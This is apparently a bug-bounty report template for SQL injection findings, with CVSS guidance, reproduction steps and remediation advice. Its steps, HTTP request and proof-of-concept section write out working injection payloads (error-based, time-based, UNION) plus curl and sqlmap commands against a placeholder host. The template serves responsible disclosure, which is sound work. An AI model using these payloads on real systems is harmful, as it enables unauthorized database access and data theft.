# SQL Injection Report Template

## Title
`SQL Injection in [endpoint] allows [database access/data extraction] via [parameter]`

---

## Summary
A SQL Injection vulnerability exists in [endpoint] that allows an attacker to execute arbitrary SQL queries against the database via the [parameter] parameter, potentially extracting sensitive data.

## Vulnerability Details
- **Type**: CWE-89: SQL Injection ([Error-based/Blind/Time-based/Union])
- **URL/Asset**: [exact URL]
- **Parameter**: [parameter name]
- **Severity**: [High/Critical] (CVSS: X.X)

## Steps to Reproduce

### Error-Based SQLi
1. Navigate to `https://target.com/search?q=test`
2. Modify parameter: `q=test' AND 1=CONVERT(int,@@version)--`
3. Observe: Error message reveals database version

### Time-Based Blind SQLi
1. Send normal request: `https://target.com/page?id=1` (responds in ~200ms)
2. Send payload: `https://target.com/page?id=1' AND SLEEP(5)--`
3. Observe: Response delayed by 5 seconds, confirming SQL injection

### Union-Based SQLi
1. Determine column count: `id=1 ORDER BY 5--` (incrementally)
2. Extract data: `id=-1 UNION SELECT 1,2,version(),4,5--`
3. Observe: Database version in response

## HTTP Request
```
GET /search?q=test'%20AND%201=CONVERT(int,@@version)-- HTTP/1.1
Host: target.com
Cookie: session=abc123
```

## HTTP Response
```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html

Error: Conversion failed when converting the nvarchar value
'Microsoft SQL Server 2019 (RTM) - 15.0.2000.5' to data type int.
```

## Proof of Concept
```bash
# Error-based: extract database version
curl "https://target.com/search?q=test'+AND+1=CONVERT(int,@@version)--"

# Time-based: confirm injection
curl -o /dev/null -s -w "Time: %{time_total}\n" \
  "https://target.com/page?id=1'+AND+SLEEP(5)--"

# Using sqlmap (detection + banner only, NO data dump)
sqlmap -u "https://target.com/search?q=test" --batch --banner
```

**Note**: I have NOT extracted any user data. The proof demonstrates the vulnerability exists and the database is accessible.

## Database Information Extracted (PoC only)
- **Database type**: [MySQL/PostgreSQL/MSSQL/Oracle]
- **Database version**: [version string]
- **Current database**: [database name]

## Impact
An attacker can:
- **Extract sensitive data**: User credentials, personal information, financial records
- **Modify data**: ALTER/UPDATE/DELETE records in the database
- **Bypass authentication**: Login as any user without credentials
- **Potential RCE**: Through database-specific functions (xp_cmdshell, LOAD_FILE, etc.)

## CVSS Guidance
- SQLi with data extraction: AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N = **9.1**
- Blind SQLi (time-based): AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N = **7.5**
- Authenticated SQLi: AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N = **8.1**

## Suggested Remediation
- Use parameterized queries / prepared statements for ALL database operations
- Implement input validation with strict type checking and allowlists
- Apply principle of least privilege to database user accounts
- Deploy WAF rules for SQL injection patterns as defense-in-depth
